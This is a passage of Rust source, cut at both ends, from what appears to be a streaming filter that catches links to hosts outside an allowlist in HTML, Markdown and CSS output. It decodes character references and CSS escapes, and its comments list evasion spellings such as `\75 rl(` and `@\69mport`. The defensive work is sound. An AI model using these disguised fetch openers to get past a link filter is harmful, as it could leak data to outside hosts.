            let quoted = trimmed.get(1..).unwrap_or("");
            let end = quoted.find(quote);
            let value = quoted.get(..end.unwrap_or(quoted.len())).unwrap_or("");
            if !budget.charge(value.len()) {
                return;
            }
            candidates.push(LinkCandidate {
                start,
                hold_start: start,
                value: Cow::Borrowed(value),
                complete: end.is_some(),
                syntax: LinkSyntax::CssUrl,
            });
        } else if trimmed.is_empty() {
            candidates.push(LinkCandidate {
                start,
                hold_start: start,
                value: Cow::Borrowed(""),
                complete: false,
                syntax: LinkSyntax::CssUrl,
            });
        }
    }
}

/// A reading of some source text, such as the text with its character
/// references decoded, that knows where each of its bytes came from.
struct MappedText<'a> {
    text: Cow<'a, str>,
    /// Source offset of the character or escape that produced each byte of
    /// `text`, plus one entry holding the source length. `None` when `text` is
    /// the source unchanged.
    origin: Option<Vec<usize>>,
    /// Bytes of `text` that more input cannot change. The rest is a reference
    /// or escape at the end of the source that the next byte could still
    /// extend, copied as it stands.
    stable_len: usize,
}

impl<'a> MappedText<'a> {
    fn unchanged(text: &'a str) -> Self {
        Self {
            text: Cow::Borrowed(text),
            origin: None,
            stable_len: text.len(),
        }
    }

    /// Source offset of byte `pos` of the reading (`pos` may be its length).
    fn source_offset(&self, pos: usize) -> usize {
        self.origin.as_ref().map_or(pos, |origin| {
            origin
                .get(pos)
                .or_else(|| origin.last())
                .copied()
                .unwrap_or(pos)
        })
    }

    /// First byte of the reading whose source offset is at least `source`.
    fn position_from_source(&self, source: usize) -> usize {
        self.origin
            .as_ref()
            .map_or(source, |origin| {
                origin.partition_point(|&offset| offset < source)
            })
            .min(self.text.len())
    }
}

/// Builds a [`MappedText`] one character at a time.
struct MappedTextBuilder {
    text: String,
    origin: Vec<usize>,
    stable_len: Option<usize>,
}

impl MappedTextBuilder {
    fn with_capacity(capacity: usize) -> Self {
        Self {
            text: String::with_capacity(capacity),
            origin: Vec::with_capacity(capacity.saturating_add(1)),
            stable_len: None,
        }
    }

    fn push(&mut self, ch: char, source: usize) {
        self.text.push(ch);
        self.origin.resize(self.text.len(), source);
    }

    /// Copies `source[from..]` as it stands and marks it unstable.
    fn push_unstable_rest(&mut self, source: &str, from: usize) {
        self.stable_len = Some(self.text.len());
        for (offset, ch) in source.get(from..).unwrap_or_default().char_indices() {
            self.push(ch, from.saturating_add(offset));
        }
    }

    fn finish(mut self, source_len: usize) -> MappedText<'static> {
        let stable_len = self.stable_len.unwrap_or(self.text.len());
        self.origin.push(source_len);
        MappedText {
            text: Cow::Owned(self.text),
            origin: Some(self.origin),
            stable_len,
        }
    }
}

/// Whether `rest`, what follows an `&` up to the end of the source, could still
/// grow into a different character reference.
fn reference_may_continue(rest: &str) -> bool {
    rest.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'#')
}

/// Decodes the character references in `source` as the HTML tokenizer does in
/// text and in attribute values: numeric references, and every named
/// reference whose expansion is ASCII, whitespace or a control character (see
/// [`ASCII_NAMED_REFERENCES`]). Any other named reference expands to a
/// character that is none of those; it is kept as written, which cannot form
/// a CSS token or an allowlisted host that the expansion would not. A legacy
/// name without a semicolon is decoded whatever follows it, as in text, which
/// decodes at least as much as an attribute value does. Unless `final_text`,
/// a reference that runs to the end of `source` may still grow and is kept as
/// written.
fn decode_references(source: &str, final_text: bool) -> MappedText<'_> {
    if !source.contains('&') {
        return MappedText::unchanged(source);
    }
    let mut out = MappedTextBuilder::with_capacity(source.len());
    let mut pos = 0usize;
    while let Some(ch) = source.get(pos..).and_then(|rest| rest.chars().next()) {
        if ch == '&' {
            let rest = source.get(pos.saturating_add(1)..).unwrap_or_default();
            if !final_text && reference_may_continue(rest) {
                out.push_unstable_rest(source, pos);
                break;
            }
            if let Some((expansion, after)) = html_reference(rest) {
                for expanded in expansion.chars() {
                    out.push(expanded, pos);
                }
                pos = source.len().saturating_sub(after.len());
                continue;
            }
        }
        out.push(ch, pos);
        pos = pos.saturating_add(ch.len_utf8());
    }
    out.finish(source.len())
}

/// CSS whitespace (CSS Syntax 4.2): space, tab, line feed, carriage return and
/// form feed.
const fn is_css_whitespace(ch: char) -> bool {
    matches!(ch, ' ' | '\t' | '\n' | '\r' | '\u{000C}')
}

/// Whether `ch` can continue a CSS identifier (CSS Syntax 4.2).
const fn is_css_ident_char(ch: char) -> bool {
    ch.is_ascii_alphanumeric() || matches!(ch, '-' | '_') || !ch.is_ascii()
}

/// What a backslash and the characters after it mean in CSS (CSS Syntax
/// 4.3.7).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum CssEscape {
    /// The escape stands for this character; reading resumes at the offset.
    Char(char, usize),
    /// A backslash before a newline, which a string drops; reading resumes at
    /// the offset.
    LineBreak(usize),
    /// The escape runs to the end of the source and the next byte could still
    /// change it.
    Unstable,
}

/// Reads the escape whose backslash ends just before `at` in `source`: up to
/// six hex digits and one optional whitespace, a newline, or any other
/// character.
fn css_escape(source: &str, at: usize, final_text: bool) -> CssEscape {
    let rest = source.get(at..).unwrap_or_default();
    let Some(first) = rest.chars().next() else {
        return if final_text {
            CssEscape::Char(char::REPLACEMENT_CHARACTER, at)
        } else {
            CssEscape::Unstable
        };
    };
    match first {
        '\n' | '\u{000C}' => CssEscape::LineBreak(at.saturating_add(1)),
        '\r' => {
            CssEscape::LineBreak(at.saturating_add(if rest.starts_with("\r\n") { 2 } else { 1 }))
        }
        _ if first.is_ascii_hexdigit() => {
            let digits = rest
                .bytes()
                .take(6)
                .take_while(u8::is_ascii_hexdigit)
                .count();
            if digits < 6 && digits == rest.len() && !final_text {
                return CssEscape::Unstable;
            }
            let decoded = u32::from_str_radix(rest.get(..digits).unwrap_or_default(), 16)
                .ok()
                .filter(|&codepoint| codepoint != 0)
                .and_then(char::from_u32)
                .unwrap_or(char::REPLACEMENT_CHARACTER);
            let after = rest.get(digits..).unwrap_or_default();
            let whitespace = if after.starts_with("\r\n") {
                2
            } else {
                usize::from(after.starts_with(is_css_whitespace))
            };
            CssEscape::Char(
                decoded,
                at.saturating_add(digits).saturating_add(whitespace),
            )
        }
        _ => CssEscape::Char(first, at.saturating_add(first.len_utf8())),
    }
}

/// Resolves every CSS escape in `source` (`\75 rl(` reads as `url(`). A
/// backslash before a newline is no escape outside a string, where it stands
/// on its own and keeps the tokens around it apart (`a\` and a newline before
/// `url(` still open a URL), so it is kept as written; openers are not found
/// inside strings, whose continuations [`css_string`] removes. Unless
/// `final_text`, an escape that runs to the end of `source` is kept as written
/// and marked unstable.
fn css_unescape(source: &str, final_text: bool) -> MappedText<'_> {
    if !source.contains('\\') {
        return MappedText::unchanged(source);
    }
    let mut out = MappedTextBuilder::with_capacity(source.len());
    let mut pos = 0usize;
    while let Some(ch) = source.get(pos..).and_then(|rest| rest.chars().next()) {
        if ch != '\\' {
            out.push(ch, pos);
            pos = pos.saturating_add(ch.len_utf8());
            continue;
        }
        match css_escape(source, pos.saturating_add(1), final_text) {
            CssEscape::Char(decoded, next) => {
                out.push(decoded, pos);
                pos = next;
            }
            CssEscape::LineBreak(_) => {
                out.push(ch, pos);
                pos = pos.saturating_add(ch.len_utf8());
            }
            CssEscape::Unstable => {
                out.push_unstable_rest(source, pos);
                break;
            }
        }
    }
    out.finish(source.len())
}

fn skip_css_whitespace(source: &str, from: usize) -> usize {
    let rest = source.get(from..).unwrap_or_default();
    from.saturating_add(
        rest.len()
            .saturating_sub(rest.trim_start_matches(is_css_whitespace).len()),
    )
}

/// Skips CSS whitespace and comments; `None` when a comment is still open at
/// the end of `source`.
fn skip_css_whitespace_and_comments(source: &str, from: usize) -> Option<usize> {
    let mut pos = skip_css_whitespace(source, from);
    while source.get(pos..).is_some_and(|rest| rest.starts_with("/*")) {
        let body = pos.saturating_add(2);
        let close = source.get(body..).unwrap_or_default().find("*/")?;
        pos = skip_css_whitespace(source, body.saturating_add(close).saturating_add(2));
    }
    Some(pos)
}

/// A CSS string token's value.
struct CssString {
    value: String,
    /// The closing quote, or a newline that ends the string, was seen.
    complete: bool,
    /// Offset just after the token.
    end: usize,
}

/// Reads the CSS string whose opening quote is at `quote_at`, resolving
/// escapes and dropping backslash-newline line continuations.
fn css_string(source: &str, quote_at: usize, final_text: bool) -> CssString {
    let quote = source
        .get(quote_at..)
        .and_then(|rest| rest.chars().next())
        .unwrap_or('"');
    let mut pos = quote_at.saturating_add(quote.len_utf8());
    let mut value = String::new();
    while let Some(ch) = source.get(pos..).and_then(|rest| rest.chars().next()) {
        pos = pos.saturating_add(ch.len_utf8());
        match ch {
            // A raw newline ends the string as a bad string; what it holds so
            // far is checked all the same.
            _ if ch == quote || matches!(ch, '\n' | '\r' | '\u{000C}') => {
                return CssString {
                    value,
                    complete: true,
                    end: pos,
                };
            }
            '\\' => match css_escape(source, pos, final_text) {
                CssEscape::Char(decoded, next) => {
                    value.push(decoded);
                    pos = next;
                }
                CssEscape::LineBreak(next) => pos = next,
                CssEscape::Unstable => break,
            },
            _ => value.push(ch),
        }
    }
    CssString {
        value,
        complete: false,
        end: source.len(),
    }
}

/// Reads the URL of a `url(` whose parenthesis ends just before `from`: a
/// string, or an unquoted run up to `)` or whitespace with its escapes
/// resolved. Returns the URL and whether its end was seen.
fn css_url_value(source: &str, from: usize, final_text: bool) -> (String, bool) {
    let start = skip_css_whitespace(source, from);
    match source.get(start..).and_then(|rest| rest.chars().next()) {
        None => (String::new(), false),
        Some('"' | '\'') => {
            let string = css_string(source, start, final_text);
            (string.value, string.complete)
        }
        Some(_) => {
            let mut value = String::new();
            let mut pos = start;
            while let Some(ch) = source.get(pos..).and_then(|rest| rest.chars().next()) {
                if ch == ')' || is_css_whitespace(ch) {
                    return (value, true);
                }
                pos = pos.saturating_add(ch.len_utf8());
                if ch != '\\' {
                    value.push(ch);
                    continue;
                }
                match css_escape(source, pos, final_text) {
                    CssEscape::Char(decoded, next) => {
                        value.push(decoded);
                        pos = next;
                    }
                    CssEscape::LineBreak(next) => pos = next,
                    CssEscape::Unstable => break,
                }
            }
            (value, false)
        }
    }
}

/// Reads the arguments of an `image-set(` whose parenthesis ends just before
/// `from`, passing every string in them, at any depth, to `on_url`. Returns
/// whether the closing parenthesis was seen.
fn css_image_set_urls(
    source: &str,
    from: usize,
    final_text: bool,
    mut on_url: impl FnMut(String, bool),
) -> bool {
    let mut depth = 1usize;
    let mut pos = from;
    while let Some(ch) = source.get(pos..).and_then(|rest| rest.chars().next()) {
        match ch {
            '"' | '\'' => {
                let string = css_string(source, pos, final_text);
                let complete = string.complete;
                on_url(string.value, complete);
                if !complete {
                    return false;
                }
                pos = string.end;
            }
            '/' if source.get(pos..).is_some_and(|rest| rest.starts_with("/*")) => {
                match skip_css_whitespace_and_comments(source, pos) {
                    Some(next) => pos = next,
                    None => return false,
                }
            }
            '\\' => match css_escape(source, pos.saturating_add(1), final_text) {
                CssEscape::Char(_, next) | CssEscape::LineBreak(next) => pos = next,
                CssEscape::Unstable => return false,
            },
            '(' => {
                depth = depth.saturating_add(1);
                pos = pos.saturating_add(1);
            }
            ')' => {
                depth = depth.saturating_sub(1);
                pos = pos.saturating_add(1);
                if depth == 0 {
                    return true;
                }
            }
            _ => pos = pos.saturating_add(ch.len_utf8()),
        }
    }
    false
}

/// What follows an `@import`.
#[derive(Debug, Clone, PartialEq, Eq)]
enum CssImport {
    /// No URL: the rule is invalid and fetches nothing.
    Nothing,
    /// More input is needed to tell.
    Incomplete,
    /// A string URL, and whether its end was seen. A `url(` is read where it
    /// is found, like any other.
    Url(String, bool),
    /// A function other than `url(`, which may name a URL the filter cannot
    /// read with certainty.
    Function,
}

/// Reads what follows an `@import` keyword that ends just before `from`:
/// whitespace and comments, then the first token.
fn css_import_target(source: &str, from: usize, final_text: bool) -> CssImport {
    let Some(start) = skip_css_whitespace_and_comments(source, from) else {
        return CssImport::Incomplete;
    };
    let Some(first) = source.get(start..).and_then(|rest| rest.chars().next()) else {
        return CssImport::Incomplete;
    };
    if matches!(first, '"' | '\'') {
        let string = css_string(source, start, final_text);
        return CssImport::Url(string.value, string.complete);
    }
    if !(is_css_ident_char(first) || first == '\\') {
        return CssImport::Nothing;
    }
    let mut name = String::new();
    let mut pos = start;
    while let Some(ch) = source.get(pos..).and_then(|rest| rest.chars().next()) {
        if is_css_ident_char(ch) {
            name.push(ch.to_ascii_lowercase());
            pos = pos.saturating_add(ch.len_utf8());
        } else if ch == '\\' {
            match css_escape(source, pos.saturating_add(1), final_text) {
                CssEscape::Char(decoded, next) => {
                    name.push(decoded.to_ascii_lowercase());
                    pos = next;
                }
                CssEscape::LineBreak(_) => return CssImport::Nothing,
                CssEscape::Unstable => return CssImport::Incomplete,
            }
        } else if ch == '(' {
            return if name == "url" {
                CssImport::Nothing
            } else {
                CssImport::Function
            };
        } else {
            return CssImport::Nothing;
        }
    }
    if final_text {
        CssImport::Nothing
    } else {
        CssImport::Incomplete
    }
}

/// The CSS tokens that fetch what follows them (review finding 3).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum CssOpener {
    /// `url(`: a string or an unquoted URL.
    Url,
    /// `image-set(` and `-webkit-image-set(`: every string is an image URL.
    ImageSet,
    /// `@import`: a string, or a `url(` read where it is found.
    Import,
}

/// CSS openers, lower case, as they read once escapes are resolved.
const CSS_OPENERS: [(&str, CssOpener); 4] = [
    ("url(", CssOpener::Url),
    ("image-set(", CssOpener::ImageSet),
    ("-webkit-image-set(", CssOpener::ImageSet),
    ("@import", CssOpener::Import),
];

/// CSS in `style` attributes, `<style>` elements and SVG `<style>` elements
/// (review finding 3). The filter does not know which of them, if any, a
/// stretch of text is in, so it reads the window two ways: as written, as an
/// HTML `<style>` element is, and with its character references decoded, as an
/// attribute value and foreign content are. In each reading, CSS escapes are
/// resolved before openers are looked for, so `\75 rl(`, `ur&#x6c;(` and
/// `@\69mport` are found; the URL after an opener is then read with CSS rules.
/// Returns where an opener may still be forming at the end of the window.
fn push_css_candidates<'a>(
    candidates: &mut Vec<LinkCandidate<'a>>,
    text: &'a str,
    html_index: &HtmlTagIndex,
    final_text: bool,
    budget: &mut LinkScanBudget,
) -> Option<usize> {
    let as_written = MappedText::unchanged(text);
    let decoded = text
        .contains('&')
        .then(|| decode_references(text, final_text));
    let mut partial: Option<usize> = None;
    for reading in std::iter::once(&as_written).chain(decoded.as_ref()) {
        if !budget.charge(reading.text.len()) {
            break;
        }
        if let Some(start) =
            push_css_reading_candidates(candidates, reading, html_index, final_text, budget)
        {
            partial = Some(partial.map_or(start, |prev| prev.min(start)));
        }
    }
    partial
}

/// [`push_css_candidates`] for one reading of the window.
fn push_css_reading_candidates(
    candidates: &mut Vec<LinkCandidate<'_>>,
    reading: &MappedText<'_>,
    html_index: &HtmlTagIndex,
    final_text: bool,
    budget: &mut LinkScanBudget,
) -> Option<usize> {
    let source = reading.text.as_ref();
    let unescaped = css_unescape(source, final_text);
    if !budget.charge(unescaped.text.len()) {
        return None;
    }
    // Where more input could still change the unescaped reading.
    let stable_end = unescaped
        .stable_len
        .min(unescaped.position_from_source(reading.stable_len));
    let lower = unescaped.text.to_ascii_lowercase();
    let to_window = |pos: usize| reading.source_offset(unescaped.source_offset(pos));

    for (pattern, opener) in CSS_OPENERS {
        for (start, _) in lower.match_indices(pattern) {
            if budget.exhausted {
                return None;
            }
            let end = start.saturating_add(pattern.len());
            if opener != CssOpener::Import
                && lower
                    .get(..start)
                    .and_then(|prefix| prefix.chars().next_back())
                    .is_some_and(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_'))
            {
                continue;
            }
            let window_start = to_window(start);
            let hold_start = html_index
                .enclosing_open_tag(window_start)
                .unwrap_or(window_start);
            let candidate = |value: String, complete: bool| LinkCandidate {
                start: window_start,
                hold_start,
                value: Cow::Owned(value),
                complete,
                syntax: LinkSyntax::Decoded,
            };
            let after = unescaped.source_offset(end);
            match opener {
                CssOpener::Url => {
                    let (value, complete) = css_url_value(source, after, final_text);
                    if !budget.charge(value.len()) {
                        return None;
                    }
                    candidates.push(candidate(value, complete));
                }
                CssOpener::ImageSet => {
                    let mut urls = Vec::new();
                    let closed =
                        css_image_set_urls(source, after, final_text, |value, complete| {
                            urls.push((value, complete));
                        });
                    if !budget.charge(urls.iter().map(|(value, _)| value.len()).sum()) {
                        return None;
                    }
                    candidates.extend(
                        urls.into_iter()
                            .map(|(value, complete)| candidate(value, complete)),
                    );
                    if !closed {
                        // The list may still name an image; held until it closes.
                        candidates.push(candidate(String::new(), false));
                    }
                }
                CssOpener::Import => {
                    let next = lower.get(end..).and_then(|rest| rest.chars().next());
                    if end >= stable_end {
                        if !final_text || next.is_some() {
                            candidates.push(candidate(String::new(), false));
                        }
                        continue;
                    }
                    if next.is_some_and(is_css_ident_char) {
                        // A longer at-keyword, such as `@imports`.
                        continue;
                    }
                    match css_import_target(source, after, final_text) {
                        CssImport::Nothing => {}
                        CssImport::Incomplete => candidates.push(candidate(String::new(), false)),
                        CssImport::Url(value, complete) => {
                            candidates.push(candidate(value, complete));
                        }
                        CssImport::Function => candidates.push(LinkCandidate::refused(
                            window_start,
                            hold_start,
                            "css_import_function",
                        )),
                    }
                }
            }
        }
    }

    // An opener may still be forming at the end: hold from the longest tail of
    // the stable reading that begins one, and from any unstable escape or
    // reference after it.
    let stable = lower.get(..stable_end).unwrap_or_default();
    let mut forming = (stable_end < lower.len()).then_some(stable_end);
    for (pattern, _) in CSS_OPENERS {
        let longest = (1..pattern.len()).rev().find(|&len| {
            pattern
                .get(..len)
                .is_some_and(|prefix| stable.ends_with(prefix))
        });
        if let Some(len) = longest {
            let start = stable_end.saturating_sub(len);
            forming = Some(forming.map_or(start, |prev| prev.min(start)));
        }
    }
    forming.map(to_window)
}

fn url_scheme(value: &str) -> Option<&str> {
    let (scheme, _) = value.split_once(':')?;
    let mut chars = scheme.chars();
    (chars.next().is_some_and(|c| c.is_ascii_alphabetic())
        && chars.all(|c| c.is_ascii_alphanumeric() || matches!(c, '+' | '-' | '.')))
    .then_some(scheme)
}

/// Every WHATWG named character reference whose expansion is ASCII or
/// whitespace: those with a semicolon, then the legacy names a tokenizer also
/// accepts without one, so that a name is matched with its semicolon first.
/// Any other named reference expands to characters that no URL host, CSS token
/// or HTML delimiter is spelled with, so it is kept as written (see
/// [`decode_references`]).
const ASCII_NAMED_REFERENCES: [(&str, &str); 69] = [
    ("AMP;", "&"),
    ("amp;", "&"),
    ("apos;", "'"),
    ("ast;", "*"),
    ("bsol;", "\\"),
    ("colon;", ":"),
    ("comma;", ","),
    ("commat;", "@"),
    ("DiacriticalGrave;", "`"),
    ("dollar;", "$"),
    ("emsp13;", "\u{2004}"),
    ("emsp14;", "\u{2005}"),
    ("emsp;", "\u{2003}"),
    ("ensp;", "\u{2002}"),
    ("equals;", "="),
    ("excl;", "!"),
    ("fjlig;", "fj"),
    ("grave;", "`"),
    ("GT;", ">"),
    ("gt;", ">"),
    ("hairsp;", "\u{200A}"),
    ("Hat;", "^"),
    ("lbrace;", "{"),
    ("lbrack;", "["),
    ("lcub;", "{"),
    ("lowbar;", "_"),
    ("lpar;", "("),
    ("lsqb;", "["),
    ("LT;", "<"),
    ("lt;", "<"),
    ("MediumSpace;", "\u{205F}"),
    ("midast;", "*"),
    ("nbsp;", "\u{00A0}"),
    ("NewLine;", "\n"),
    ("NonBreakingSpace;", "\u{00A0}"),
    ("num;", "#"),
    ("numsp;", "\u{2007}"),
    ("percnt;", "%"),
    ("period;", "."),
    ("plus;", "+"),
    ("puncsp;", "\u{2008}"),
    ("quest;", "?"),
    ("QUOT;", "\""),
    ("quot;", "\""),
    ("rbrace;", "}"),
    ("rbrack;", "]"),
    ("rcub;", "}"),
    ("rpar;", ")"),
    ("rsqb;", "]"),
    ("semi;", ";"),
    ("sol;", "/"),
    ("Tab;", "\t"),
    ("ThickSpace;", "\u{205F}\u{200A}"),
    ("thinsp;", "\u{2009}"),
    ("ThinSpace;", "\u{2009}"),
    ("UnderBar;", "_"),
    ("verbar;", "|"),
    ("vert;", "|"),
    ("VerticalLine;", "|"),
    ("VeryThinSpace;", "\u{200A}"),
    ("AMP", "&"),
    ("amp", "&"),
    ("GT", ">"),
    ("gt", ">"),
    ("LT", "<"),
    ("lt", "<"),
    ("nbsp", "\u{00A0}"),
    ("QUOT", "\""),
    ("quot", "\""),
];

/// What a character reference stands for.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Expansion {
    /// A numeric reference.
    Char(char),
    /// A named reference, which may stand for two characters.
    Named(&'static str),
}

impl Expansion {
    fn chars(self) -> std::iter::Chain<std::option::IntoIter<char>, std::str::Chars<'static>> {
        match self {
            Self::Char(ch) => Some(ch).into_iter().chain("".chars()),
            Self::Named(text) => None.into_iter().chain(text.chars()),
        }
    }
}

/// Reads the character reference whose `&` ends just before `tail`: a numeric
/// reference, or a name from [`ASCII_NAMED_REFERENCES`]. Returns what it stands
/// for and the text after it. A numeric reference to NUL, a surrogate, a C1
/// control or a code point out of range stands for U+FFFD, which a spelling
/// never drops; the tokenizer maps most C1 values to other non-ASCII
/// characters, which a host cannot be spelled with either.
fn html_reference(tail: &str) -> Option<(Expansion, &str)> {
    if let Some(numeric) = tail.strip_prefix('#') {
        let (digits, radix) = numeric
            .strip_prefix(['x', 'X'])
            .map_or((numeric, 10), |n| (n, 16));
        let end = digits
            .find(|c: char| !c.is_digit(radix))
            .unwrap_or(digits.len());
        if end == 0 {
            return None;
        }
        let codepoint = u32::from_str_radix(digits.get(..end)?, radix)
            .ok()
            .filter(|&cp| cp != 0 && !(0x80..=0x9F).contains(&cp))
            .and_then(char::from_u32)
            .unwrap_or(char::REPLACEMENT_CHARACTER);
        let suffix = digits.get(end..)?;
        return Some((
            Expansion::Char(codepoint),
            suffix.strip_prefix(';').unwrap_or(suffix),
        ));
    }
    ASCII_NAMED_REFERENCES
        .iter()
        .find_map(|&(name, expansion)| {
            tail.strip_prefix(name)
                .map(|rest| (Expansion::Named(expansion), rest))
        })
}

/// Unescapes CommonMark §2.4 backslash-escaped ASCII punctuation (`\.` -> `.`).
fn unescape_commonmark_backslash(raw: &str) -> String {
    let mut out = String::with_capacity(raw.len());
    let mut chars = raw.chars().peekable();
    while let Some(c) = chars.next() {
        if c == '\\'
            && let Some(&next) = chars.peek()
            && next.is_ascii_punctuation()
        {
            out.push(next);
            let _ = chars.next();
            continue;
        }
        out.push(c);
    }
    out
}

/// Finds the terminating unescaped whitespace or `')'` of an unquoted CSS
/// `url(...)` token while consuming CSS Syntax §4.3.7 backslash escapes
/// (including the single optional whitespace following `\<1-6 hex digits>`).
fn find_unquoted_css_url_end(inner: &str) -> Option<usize> {
    let mut idx = 0usize;
    while let Some(c) = inner.get(idx..).and_then(|s| s.chars().next()) {
        if c == ')' || c.is_whitespace() {
            return Some(idx);
        }
        idx = idx.saturating_add(c.len_utf8());
        if c == '\\' {
            let after_bs = inner.get(idx..).unwrap_or("");
            let first = after_bs.chars().next()?;
            if matches!(first, '\n' | '\r' | '\u{000C}') {
                continue;
            }
            if first.is_ascii_hexdigit() {
                let mut hex_bytes = 0usize;
                for ch in after_bs.chars().take(6) {
                    if ch.is_ascii_hexdigit() {
                        hex_bytes = hex_bytes.saturating_add(ch.len_utf8());
                    } else {
                        break;
                    }
                }
                idx = idx.saturating_add(hex_bytes);
                let after_hex = inner.get(idx..).unwrap_or("");
                if after_hex.starts_with("\r\n") {
                    idx = idx.saturating_add(2);
                } else if after_hex.starts_with([' ', '\t', '\n', '\r', '\u{000C}']) {
                    idx = idx.saturating_add(1);
                }
            } else {
                idx = idx.saturating_add(first.len_utf8());
            }
        }
    }
    None
}

/// Unescapes CSS Syntax §4.3.7 backslash escapes (`\2e ` -> `.`, `\.` -> `.`).
fn unescape_css_backslash(raw: &str) -> String {
    let mut out = String::with_capacity(raw.len());
    let mut rest = raw;
    while let Some(c) = rest.chars().next() {
        rest = rest.get(c.len_utf8()..).unwrap_or("");
        if c != '\\' {
            out.push(c);
            continue;
        }
        let Some(first) = rest.chars().next() else {
            out.push('\\');
            break;
        };
        if matches!(first, '\n' | '\r' | '\u{000C}') {
            out.push('\\');
            continue;
        }
        if first.is_ascii_hexdigit() {
            let mut hex_bytes = 0usize;
            for ch in rest.chars().take(6) {
                if ch.is_ascii_hexdigit() {
                    hex_bytes = hex_bytes.saturating_add(ch.len_utf8());
                } else {
                    break;
                }
            }
            let hex_slice = rest.get(..hex_bytes).unwrap_or("");
            let decoded = u32::from_str_radix(hex_slice, 16)
                .ok()
                .filter(|&cp| cp != 0)
                .and_then(char::from_u32)
                .unwrap_or(char::REPLACEMENT_CHARACTER);
            out.push(decoded);
            rest = rest.get(hex_bytes..).unwrap_or("");
            if rest.starts_with("\r\n") {
                rest = rest.get(2..).unwrap_or("");
            } else if rest.starts_with([' ', '\t', '\n', '\r', '\u{000C}']) {
                rest = rest.get(1..).unwrap_or("");
            }
        } else {
            out.push(first);
            rest = rest.get(first.len_utf8()..).unwrap_or("");
        }
    }
    out
}

/// Spells `value` as a URL parser reads it once its character references are
/// decoded: lower case, `\` as `/`, without whitespace or control characters.
fn link_spelling(value: &str) -> String {
    spell_link(value, true)
}

/// [`link_spelling`], decoding character references only if `decode`.
fn spell_link(value: &str, decode: bool) -> String {
    fn push_spelled(url: &mut String, c: char) {
        if !c.is_control() && !c.is_whitespace() {
            url.push(if c == '\\' {
                '/'
            } else {
                c.to_ascii_lowercase()
            });
        }
    }
    let mut url = String::with_capacity(value.len());
    let mut rest = value;
    while let Some(c) = rest.chars().next() {
        rest = rest.get(c.len_utf8()..).unwrap_or("");
        if c == '&'
            && decode
            && let Some((expansion, suffix)) = html_reference(rest)
        {
            for decoded in expansion.chars() {
                push_spelled(&mut url, decoded);
            }
            rest = suffix;
            continue;
        }
        push_spelled(&mut url, c);
    }
    url
}

/// Produces all renderer-plausible URL spellings for `value` under `syntax`.
///
/// For Markdown and CSS destinations containing `'\\'`, returns both the
/// backslash-unescaped interpretation (CommonMark §2.4 / CSS §4.3.7) and the
/// literal WHATWG `\` -> `/` interpretation so parser differentials between
/// renderers cannot evade `allowed_link_hosts` (`NTG-SWARM-013`).
///
/// A [`LinkSyntax::Decoded`] value has had its references decoded once
/// already. It is spelled both as it stands and decoded again, so a value that
/// is decoded once more, or not, on its way to a fetch is checked either way.
fn candidate_spellings(value: &str, syntax: LinkSyntax) -> Vec<String> {
    let whatwg = link_spelling(value);
    if syntax == LinkSyntax::Decoded {
        let as_decoded = spell_link(value, false);
        return if as_decoded == whatwg {
            vec![whatwg]
        } else {
            vec![as_decoded, whatwg]
        };
    }
    if !value.contains('\\') {
        return vec![whatwg];
    }
    let unescaped = match syntax {
        LinkSyntax::MarkdownDest => Some(link_spelling(&unescape_commonmark_backslash(value))),
        LinkSyntax::CssUrl => Some(link_spelling(&unescape_css_backslash(value))),
        LinkSyntax::HtmlAttr | LinkSyntax::Autolink | LinkSyntax::Decoded | LinkSyntax::Refused => {
            None
        }
    };
    match unescaped {
        Some(u) if u != whatwg => vec![u, whatwg],
        _ => vec![whatwg],
    }
}

// An unfinished numeric reference or trailing backslash escape can gain
// another character in the next chunk. Only use characters whose
// interpretation is already stable to accept a host.
fn stable_url_prefix(raw: &str, syntax: LinkSyntax) -> &str {
    let mut trimmed = raw;
    if matches!(syntax, LinkSyntax::MarkdownDest | LinkSyntax::CssUrl)
        && let Some(bs_pos) = trimmed.rfind('\\')
    {
        let after_bs = trimmed.get(bs_pos.saturating_add(1)..).unwrap_or("");
        let trailing_bs_count = trimmed
            .get(..=bs_pos)
            .unwrap_or("")
            .chars()
            .rev()
            .take_while(|&c| c == '\\')
            .count();
        let is_odd_bs = trailing_bs_count % 2 == 1;
        let unstable_escape = match syntax {
            LinkSyntax::MarkdownDest => is_odd_bs && after_bs.is_empty(),
            LinkSyntax::CssUrl => {
                is_odd_bs
                    && (after_bs.is_empty()
                        || (after_bs.len() <= 6 && after_bs.chars().all(|c| c.is_ascii_hexdigit())))
            }
            LinkSyntax::HtmlAttr
            | LinkSyntax::Autolink
            | LinkSyntax::Decoded
            | LinkSyntax::Refused => false,
        };
        if unstable_escape {
            trimmed = trimmed.get(..bs_pos).unwrap_or("");
        }
    }
    if let Some((prefix, after_amp)) = trimmed.rsplit_once('&')
        && (after_amp.is_empty()
            || after_amp.starts_with('#')
            || after_amp.starts_with(|c: char| c.is_ascii_alphabetic()))
        && !after_amp.contains([';', '/', '?'])
    {
        return prefix;
    }
    trimmed
}

fn partial_ready_for_check(url: &str) -> bool {
    if let Some(authority) = url
        .strip_prefix("https://")
        .or_else(|| url.strip_prefix("http://"))
        .or_else(|| url.strip_prefix("//"))
    {
        return authority.contains(['/', '?', '#']);
    }
    if let Some(scheme) = url_scheme(url) {
        return !matches!(scheme, "http" | "https");
    }
    false
}

fn link_finding(
    text: &str,
    base_html_state: HtmlTagState,
    allowed_hosts: &BTreeSet<String>,
    is_eof: bool,
) -> Option<StreamFindingKind> {
    let drop_before = text.len().saturating_sub(LINK_TAIL_MAX_BYTES);
    let LinkScan {
        candidates,
        mut budget,
        partial_css_opener,
        ..
    } = scan_links(text, base_html_state, is_eof);
    if partial_css_opener.is_some_and(|start| start < drop_before) {
        // A CSS opener, or a character reference that may complete one (a
        // numeric reference takes any number of leading zeros), is still
        // forming where the window is about to drop it.
        return Some(StreamFindingKind::DisallowedLink {
            host_or_scheme: "oversized_unclosed_link".to_owned(),
        });
    }
    for candidate in candidates {
        if candidate.syntax == LinkSyntax::Refused {
            return Some(StreamFindingKind::DisallowedLink {
                host_or_scheme: candidate.value.into_owned(),
            });
        }
        // Spelling a value costs a few times its length.
        if !budget.charge(candidate.value.len().saturating_mul(4)) {
            return Some(StreamFindingKind::DisallowedLink {
                host_or_scheme: LINK_SCAN_BUDGET_FINDING.to_owned(),
            });
        }
        let value = if candidate.complete || is_eof {
